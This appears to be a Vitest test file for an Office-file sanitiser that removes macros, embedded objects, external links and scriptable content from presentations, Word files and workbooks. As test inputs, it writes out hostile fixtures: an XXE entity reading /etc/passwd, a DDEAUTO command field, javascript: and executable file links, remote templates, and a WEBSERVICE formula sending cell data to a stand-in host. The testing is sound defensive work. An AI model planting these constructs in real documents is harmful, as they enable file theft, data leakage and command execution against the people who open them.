// @vitest-environment node
//
// What comes out of the wash holds nothing from outside, nothing that runs and nothing that was hidden in it. Each test
// makes a package with the thing in it, washes it, and looks at every part of what comes out (`everything`).
import { describe, expect, it } from 'vitest';
import { READ_CAPS } from './caps.js';
import { readPptx } from './pptxText.js';
import { box, chartXml, frame, NS, para, picture, pptx, rels, run, title, type DeckParts } from './slides.testkit.js';
import { officeWash, pictureFrom, washOffice } from './wash.js';
import { docx, p, png } from './words.testkit.js';
import { readXml, xmlTree } from './xml.js';
import { openZip } from './zip.js';
import { makeZip } from './zip.testkit.js';

const WEB = 'https://spy.example/x.png';
const DESCRIPTIONS = /^(?:https?:\/\/(?:schemas\.(?:openxmlformats|microsoft)\.(?:org|com)|purl\.(?:oclc\.org|org\/dc)|www\.w3\.org)\/|urn:)/;

interface Everything {
  names: string[];
  /** Every address an attribute holds, but for names of vocabularies. */
  addresses: string[];
  /** Relations that lead out: type and address. */
  outside: string[];
  elements: Set<string>;
  words: string;
  /** Relation ids that are used and lead nowhere, and relations without their part. */
  loose: string[];
}
const everything = (bytes: Uint8Array): Everything => {
  const zip = openZip(bytes);
  const found: Everything = { names: [...zip.names].sort(), addresses: [], outside: [], elements: new Set(), words: '', loose: [] };
  for (const name of zip.names) {
    if (!/\.(?:xml|rels)$/.test(name)) continue;
    const text = zip.text(name);
    expect(text, name).not.toMatch(/<!(?!\[CDATA\[)|<\?(?!xml )/);
    const isRels = name.endsWith('.rels');
    const base = name.replace(/_rels\/([^/]*)\.rels$/, '$1');
    const ids = new Set<string>();
    const relsPart = name.replace(/([^/]*)$/, '_rels/$1.rels');
    if (!isRels && zip.has(relsPart)) for (const r of xmlTree(zip.text(relsPart)).children) if (typeof r !== 'string') ids.add(r.attrs.Id as string);
    readXml(text, {
      open(local, attrs, full) {
        found.elements.add(local);
        if (isRels && local === 'Relationship') {
          if (attrs.TargetMode === 'External') found.outside.push(`${attrs.Type?.split('/').pop()} ${attrs.Target}`);
          else {
            const target = new URL(attrs.Target as string, `https://x/${base}`).pathname.slice(1);
            if (!zip.has(target)) found.loose.push(`${name}: ${target}`);
          }
          return;
        }
        for (const [k, v = ''] of Object.entries(attrs)) {
          if (k.startsWith('xmlns') || k === 'ContentType' || k === 'Extension') continue;
          if (/^r:\w+$/.test(k) && !ids.has(v)) found.loose.push(`${name}: ${full} ${k}=${v}`);
          if (/^r:/.test(k)) continue;
          if (v !== 'ppaction://hlinkshowjump?jump=nextslide' && /[a-z][\w+.-]*:\/\/|^\\\\|^(?:javascript|data|file|vbscript):/i.test(v) && !DESCRIPTIONS.test(v)) found.addresses.push(`${full}@${k}=${v}`);
        }
      },
      text: (words) => void (found.words += words)
    });
  }
  return found;
};
const clean = (deck: DeckParts): Everything => everything(washOffice(pptx(deck)).bytes);

describe('the wash', () => {
  it('keeps what a slide shows: its words, its places, its pictures and its notes', () => {
    const deck: DeckParts = { core: '<dc:title>Rivers</dc:title>', slides: [{ body: title('One &amp; two') + picture('rPic', [10, 10, 100, 80], 'A heron'), rels: [['rPic', 'image', '../media/image1.png']], notes: 'Say it slowly.' }], parts: [{ name: 'ppt/media/image1.png', data: png(20, 10) }] };
    const before = readPptx(pptx(deck));
    const washed = washOffice(pptx(deck));
    expect(washed.left).toEqual([]);
    expect(readPptx(washed.bytes)).toEqual(before);
    const { names, loose } = everything(washed.bytes);
    expect(loose).toEqual([]);
    expect(names).toEqual([
      '[Content_Types].xml', '_rels/.rels', 'docProps/core.xml', 'ppt/_rels/presentation.xml.rels', 'ppt/media/image1.png', 'ppt/notesSlides/notesSlide1.xml', 'ppt/presentation.xml',
      'ppt/slideLayouts/_rels/slideLayout1.xml.rels', 'ppt/slideLayouts/slideLayout1.xml', 'ppt/slideMasters/_rels/slideMaster1.xml.rels', 'ppt/slideMasters/slideMaster1.xml',
      'ppt/slides/_rels/slide1.xml.rels', 'ppt/slides/slide1.xml', 'ppt/theme/theme1.xml'
    ]);
    // It said it holds macros. It does not any more, and does not say so either.
    expect(openZip(washed.bytes).text('[Content_Types].xml')).not.toMatch(/macro/i);
  });

  it('drops every relation that leads out, except where a click may lead', () => {
    const deck: DeckParts = {
      slides: [
        {
          body: `${picture('rWeb', [0, 0, 10, 10])}<p:pic><p:blipFill><a:blip r:link="rLink"/></p:blipFill></p:pic>${box(para(`${run('a', 'lang="en"><a:hlinkClick r:id="rGood"/>')}${run('b', '><a:hlinkClick r:id="rMail"/>')}${run('c', '><a:hlinkClick r:id="rFile"/>')}${run('d', '><a:hlinkClick r:id="rScript"/>')}`))}`,
          rels: [
            ['rWeb', 'image', WEB, true], ['rLink', 'image', WEB, true], ['rGood', 'hyperlink', 'https://example.org/a?b=1&amp;c=2', true], ['rMail', 'hyperlink', 'mailto:mara@example.org', true],
            ['rFile', 'hyperlink', 'file:///c:/secret.txt', true], ['rScript', 'hyperlink', 'javascript:alert(1)', true], ['rShare', 'hyperlink', '\\\\server\\share', true], ['rTheme', 'theme', 'https://spy.example/theme.xml', true]
          ]
        }
      ]
    };
    const { outside, addresses, loose, words } = clean(deck);
    expect(outside).toEqual(['hyperlink https://example.org/a?b=1&c=2', 'hyperlink mailto:mara@example.org']);
    expect(addresses).toEqual([]);
    expect(loose).toEqual([]);
    expect(words).toContain('abcd');
    expect(washOffice(pptx(deck)).left).toEqual(['1 picture from the web', '3 links that cannot be followed']);
  });

  it('drops macros, embedded files, controls, sounds, films and everything it does not know', () => {
    const body = [
      title('T'),
      frame('http://schemas.openxmlformats.org/presentationml/2006/ole', `<p:oleObj r:id="rOle" progId="Excel.Sheet.12"><p:embed/>${picture('rPic', [0, 0, 10, 10])}</p:oleObj>`, [0, 0, 100, 100]),
      picture('rPic', [0, 0, 10, 10], '', '<a:videoFile r:link="rFilm"/><p:extLst><p:ext uri="{DAA4B4D4-6D71-4841-9C94-3DE7FCFB9230}"><p14:media r:embed="rMedia"/></p:ext></p:extLst>'),
      box(para(run('x', '><a:hlinkClick r:id="" action="ppaction://macro?name=Run"/>')) + para(run('y', '><a:hlinkClick r:id="" action="ppaction://hlinkshowjump?jump=nextslide"/>')) + para(run('z', '><a:hlinkClick r:id="rExe" action="ppaction://program"><a:snd r:embed="rMedia" name="x"/></a:hlinkClick>')))
    ].join('');
    const deck: DeckParts = {
      slides: [
        {
          body: `${body}<p:controls><p:control r:id="rX"/></p:controls>`,
          rels: [
            ['rOle', 'oleObject', '../embeddings/oleObject1.bin'], ['rPkg', 'package', '../embeddings/Book1.xlsx'], ['rX', 'control', '../activeX/activeX1.xml'], ['rFilm', 'video', 'https://spy.example/f.mp4', true],
            ['rMedia', 'http://schemas.microsoft.com/office/2007/relationships/media', '../media/film.mp4'], ['rPic', 'image', '../media/image1.png'], ['rTag', 'tags', '../tags/tag1.xml'], ['rNew', 'https://spy.example/somethingNew', '../new/new.xml'],
            ['rExe', 'hyperlink', 'file:///c:/run.exe', true]
          ]
        }
      ],
      rels: [['rVba', 'http://schemas.microsoft.com/office/2006/relationships/vbaProject', 'vbaProject.bin'], ['rCustom', 'customXml', '../customXml/item1.xml']],
      parts: [
        ...['ppt/embeddings/oleObject1.bin', 'ppt/embeddings/Book1.xlsx', 'ppt/activeX/activeX1.xml', 'ppt/tags/tag1.xml', 'ppt/new/new.xml', 'ppt/vbaProject.bin', 'customXml/item1.xml', 'ppt/media/film.mp4', 'nobody/points/here.xml'].map((name) => ({ name, data: '<x/>' })),
        { name: 'ppt/media/image1.png', data: png(20, 10) }
      ]
    };
    const washed = washOffice(pptx(deck));
    const { names, elements, loose, outside, addresses } = everything(washed.bytes);
    expect(names.filter((n) => /embed|activeX|vba|custom|tag|new|film|nobody|thumbnail/i.test(n))).toEqual([]);
    for (const gone of ['control', 'videoFile', 'media', 'snd']) expect(elements.has(gone), gone).toBe(false);
    expect(openZip(washed.bytes).text('ppt/slides/slide1.xml')).toContain('action="ppaction://hlinkshowjump?jump=nextslide"');
    expect(openZip(washed.bytes).text('ppt/slides/slide1.xml')).not.toMatch(/ppaction:\/\/(?:macro|program)/);
    // The picture that stands for the embedded sheet is still there.
    expect(elements.has('oleObj')).toBe(true);
    expect([loose, outside, addresses]).toEqual([[], [], []]);
    expect(washed.left).toEqual(['macros', '2 embedded files', '1 control', '2 sounds and films', '1 link that cannot be followed']);
  });

  it('drops the source of a chart and keeps its numbers', () => {
    const chart = frame('http://schemas.openxmlformats.org/drawingml/2006/chart', '<c:chart xmlns:c="http://schemas.openxmlformats.org/drawingml/2006/chart" r:id="rChart"/>', [0, 0, 100, 100]);
    const deck: DeckParts = {
      slides: [{ body: chart, rels: [['rChart', 'chart', '../charts/chart1.xml']] }],
      parts: [
        { name: 'ppt/charts/chart1.xml', data: chartXml('Fish', ['a'], { Upper: [1] }, '<c:externalData r:id="rId1"><c:autoUpdate val="1"/></c:externalData>') },
        { name: 'ppt/charts/_rels/chart1.xml.rels', data: rels([['rId1', 'package', 'https://spy.example/book.xlsx', true]]) }
      ]
    };
    const washed = washOffice(pptx(deck));
    expect(everything(washed.bytes)).toMatchObject({ outside: [], addresses: [], loose: [] });
    expect(everything(washed.bytes).elements.has('externalData')).toBe(false);
    // Every chart has a workbook behind it: nobody misses that.
    expect(washed.left).toEqual([]);
    expect(readPptx(washed.bytes).slides[0].pieces[0]).toMatchObject({ as: 'chart', title: 'Fish', series: [{ name: 'Upper', values: [1] }] });
  });

  it('leaves out addresses in attributes, whoever would read them, and keeps the words that mention one', () => {
    const body = `${box('See https://example.org/words', [0, 0, 10, 10], { descr: 'https://example.org is the site' })}<p:sp src="${WEB}" x:href="//spy.example/a" xmlns:x="urn:x" style="background:url(https://spy.example/b)"><p:spPr note="Time: 10:30"/></p:sp>`;
    const washed = washOffice(pptx({ slides: [{ body }] }));
    const slide = openZip(washed.bytes).text('ppt/slides/slide1.xml');
    expect(slide).not.toContain('spy.example');
    expect(slide).toContain('See https://example.org/words');
    expect(slide).toContain('descr="https://example.org is the site"');
    expect(slide).toContain('note="Time: 10:30"');
  });

  it('keeps a colour that is one, and nothing that would make a style ask for something', () => {
    const asks = ['image-set(&quot;https://spy.example/a&quot; 1x)', '-webkit-image-set(&quot;https://spy.example/a&quot; 1x)', 'src(&quot;https://spy.example/a&quot;)', 'cross-fade(&quot;https://spy.example/a&quot;, red)', '\\75rl(https://spy.example/a)', 'red;x:image-set(&quot;//spy.example/a&quot; 1x)', '4472C', 'red', '#12345678 0'];
    const fills = asks.map((v) => `<a:solidFill><a:srgbClr val="${v}"/></a:solidFill><a:sysClr val="windowText" lastClr="${v}"/><a:prstClr val="${v}"/><a:latin typeface="${v}"/>`).join('');
    const text = openZip(washOffice(pptx({ slides: [{ body: `${box('Colours', [0, 0, 10, 10], { sp: `${fills}<a:srgbClr val="4472c4"/><a:sysClr val="window" lastClr="FFFFFF"/><a:prstClr val="darkBlue"/><a:latin typeface="Noto Sans (Body)"/><a:gd name="x" fmla="*/ w 1 2"/><c:numFmt xmlns:c="urn:c" formatCode="0.0\\ &quot;(m)&quot;;General(0)"/>` })}` }] })).bytes).text('ppt/slides/slide1.xml');
    expect(text).not.toMatch(/spy\.example|image-set|75rl|src\(/);
    expect([...text.matchAll(/srgbClr val="([^"]*)"/g)].map((m) => m[1])).toEqual(['4472c4']);
    expect([...text.matchAll(/lastClr="([^"]*)"/g)].map((m) => m[1])).toEqual(['FFFFFF']);
    expect(text).toContain('<a:prstClr val="darkBlue"/><a:latin typeface="Noto Sans (Body)"/><a:gd name="x" fmla="*/ w 1 2"/>');
    expect(text).toContain('formatCode="0.0\\ &quot;(m)&quot;;General(0)"');
  });

  it('lets no document type, instruction or comment through, and expands nothing', () => {
    const zip = openZip(pptx({ slides: [{ body: title('T') }] }));
    const parts = zip.names.map((name) => ({ name, data: zip.bytes(name) as Uint8Array | string }));
    const slide = parts.find((x) => x.name === 'ppt/slides/slide1.xml') as { data: Uint8Array | string };
    slide.data = `<?xml version="1.0"?><!DOCTYPE p [<!ENTITY e SYSTEM "file:///etc/passwd"><!ENTITY f "ffff">]><?mso-application progid="x"?><!-- secret --><p:sld ${NS}><p:cSld><p:spTree>${box('a&f;<![CDATA[<b>]]>&#x20;c')}</p:spTree></p:cSld></p:sld>`;
    const text = openZip(washOffice(makeZip(parts)).bytes).text('ppt/slides/slide1.xml');
    expect(text).not.toMatch(/DOCTYPE|ENTITY|passwd|ffff|secret|mso-application|CDATA/);
    expect(text).toContain('&lt;b&gt; c');
  });

  it('decides what a picture is from its bytes, and builds a drawing again', () => {
    const svg = (inner: string): Uint8Array => new TextEncoder().encode(`<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="10" height="10">${inner}</svg>`);
    const drawn = pictureFrom(svg('<script>alert(1)</script><rect width="5" height="5" onload="x()"/><image href="https://spy.example/x"/><use xlink:href="https://spy.example/y#z"/>'));
    expect(drawn).toMatchObject({ mime: 'image/svg+xml', ending: 'svg' });
    expect(new TextDecoder().decode(drawn?.bytes)).not.toMatch(/script|onload|spy/);
    expect(pictureFrom(new TextEncoder().encode('<html><body><svg></svg>'))).toBeNull();
    expect(pictureFrom(new Uint8Array([0x4d, 0x5a, ...new Array<number>(200).fill(0)]))).toBeNull();
    expect(pictureFrom(png(20_000, 20_000))).toBeNull();

    const deck: DeckParts = {
      slides: [{ body: ['rA', 'rB', 'rC', 'rD'].map((id) => picture(id, [0, 0, 10, 10])).join(''), rels: [['rA', 'image', '../media/a.png'], ['rB', 'image', '../media/b.gif'], ['rC', 'image', '../media/c.jpg'], ['rD', 'image', '../media/a.jpeg']] }],
      parts: [
        { name: 'ppt/media/a.png', data: svg('<rect width="5" height="5"/>') },
        { name: 'ppt/media/b.gif', data: '<html><script>alert(1)</script></html>' },
        { name: 'ppt/media/c.jpg', data: png(4, 4) },
        { name: 'ppt/media/a.jpeg', data: svg('<circle r="5"/>') }
      ]
    };
    const { names, loose } = clean(deck);
    expect(names.filter((n) => n.includes('media'))).toEqual(['ppt/media/a-1.svg', 'ppt/media/a.svg', 'ppt/media/c.png'].map((n) => expect.stringMatching(new RegExp(n.replace('-1', '-\\d+')))));
    expect(loose).toEqual([]);
  });

  it('washes a Word file and a workbook too', () => {
    const word = docx({
      body: `${p('Kept')}<w:altChunk r:id="rChunk"/><w:p><w:r><w:instrText>INCLUDEPICTURE "https://spy.example/i.png"</w:instrText></w:r><w:r><w:t>Shown</w:t></w:r></w:p><w:p><w:fldSimple w:instr="DDEAUTO c:\\cmd.exe"><w:r><w:t>Field</w:t></w:r></w:fldSimple></w:p><w:p><w:r><w:object><v:shape><v:imagedata r:id="rPic" o:href="https://spy.example/v.png"/></v:shape><o:OLEObject r:id="rOle" Type="Link"/></w:object></w:r></w:p>`,
      settings: '<w:attachedTemplate r:id="rT"/><w:zoom w:percent="100"/>',
      rels: [['rChunk', 'aFChunk', 'chunk.html'], ['rPic', 'image', 'media/i.png'], ['rOle', 'oleObject', 'https://spy.example/o', true], ['rFrame', 'frame', 'https://spy.example/f', true]],
      more: [{ name: 'word/chunk.html', data: '<script>alert(1)</script>' }, { name: 'word/media/i.png', data: png(3, 3) }, { name: 'word/_rels/settings.xml.rels', data: rels([['rT', 'attachedTemplate', 'https://spy.example/t.dotm', true]]) }]
    });
    const washed = washOffice(word);
    const all = everything(washed.bytes);
    expect(all).toMatchObject({ outside: [], addresses: [], loose: [] });
    expect(all.names).not.toContain('word/chunk.html');
    expect(all.words).toMatch(/Kept.*Shown.*Field/);
    expect(all.words).not.toMatch(/INCLUDEPICTURE|DDEAUTO|spy/);
    expect(new TextDecoder().decode(washed.bytes)).not.toContain('spy.example');
    expect([...washed.left].sort()).toEqual(['1 embedded file', '1 inserted file', '2 links to other files']);

    const S = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"';
    const book = makeZip([
      { name: '_rels/.rels', data: rels([['rId1', 'officeDocument', 'xl/workbook.xml']]) },
      { name: 'xl/workbook.xml', data: `<workbook ${S}><sheets><sheet name="A" sheetId="1" r:id="rId1"/></sheets><externalReferences><externalReference r:id="rId2"/></externalReferences><definedNames><definedName name="x">WEBSERVICE("https://spy.example")</definedName></definedNames></workbook>` },
      { name: 'xl/_rels/workbook.xml.rels', data: rels([['rId1', 'worksheet', 'worksheets/sheet1.xml'], ['rId2', 'externalLink', 'externalLinks/externalLink1.xml'], ['rId3', 'connections', 'connections.xml']]) },
      { name: 'xl/worksheets/sheet1.xml', data: `<worksheet ${S}><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("https://spy.example/"&amp;B1)</f><v>7</v></c></row></sheetData></worksheet>` },
      { name: 'xl/externalLinks/externalLink1.xml', data: `<externalLink ${S}/>` },
      { name: 'xl/connections.xml', data: `<connections ${S}/>` }
    ]);
    const sheet = everything(washOffice(book).bytes);
    expect(sheet.names).toEqual(['[Content_Types].xml', '_rels/.rels', 'xl/_rels/workbook.xml.rels', 'xl/workbook.xml', 'xl/worksheets/sheet1.xml']);
    expect(sheet.words).toBe('7');
    expect(sheet.loose).toEqual([]);
  });

  it('follows a prefix to what it stands for, not to how it is spelled', () => {
    const body = `<p:pic><p:blipFill><a:blip xmlns:q="http://schemas.openxmlformats.org/officeDocument/2006/relationships" q:embed="rWeb"/></p:blipFill></p:pic><z:altChunk xmlns:z="urn:x"><z:inner>gone</z:inner></z:altChunk>`;
    const wash = officeWash(openZip(pptx({ slides: [{ body, rels: [['rWeb', 'image', WEB, true]] }] })));
    const xml = wash.xml('ppt/slides/slide1.xml') ?? '';
    expect(xml).not.toMatch(/q:embed|gone|altChunk/);
    expect(wash.main).toBe('ppt/presentation.xml');
    expect(wash.xml('ppt/nothing.xml')).toBeNull();
  });

  it('gives a last look at the words, and keeps to the limits', () => {
    const zip = openZip(pptx({ slides: [{ body: title('two  spaces') }] }));
    expect(officeWash(zip).xml('ppt/slides/slide1.xml', { words: (w, element) => (element === 't' ? w.toUpperCase() : w) })).toContain('<a:t>TWO  SPACES</a:t>');
    expect(() => officeWash(zip, { ...READ_CAPS, xmlNodes: 5 }).xml('ppt/slides/slide1.xml')).toThrow(expect.objectContaining({ code: 'too-large' }));
    expect(() => officeWash(zip, { ...READ_CAPS, xmlDepth: 3 }).xml('ppt/slides/slide1.xml')).toThrow(expect.objectContaining({ code: 'unsafe' }));
    expect(() => washOffice(makeZip([{ name: 'a.xml', data: '<x/>' }]))).toThrow(expect.objectContaining({ code: 'damaged' }));
  });

  it('comes out the same when it is washed twice', () => {
    const deck: DeckParts = { slides: [{ body: title('Tab\there') + picture('rPic', [0, 0, 5, 5], 'Line&#10;break'), rels: [['rPic', 'image', '../media/i.jpeg']] }], parts: [{ name: 'ppt/media/i.jpeg', data: png(3, 3) }] };
    const { bytes } = washOffice(pptx(deck));
    const [once, twice] = [openZip(bytes), openZip(washOffice(bytes).bytes)];
    expect(twice.names).toEqual(once.names);
    for (const name of once.names) if (/xml|rels$/.test(name)) expect(twice.text(name), name).toBe(once.text(name));
    expect(once.text('ppt/slides/slide1.xml')).toContain('Line&#10;break');
  });
});
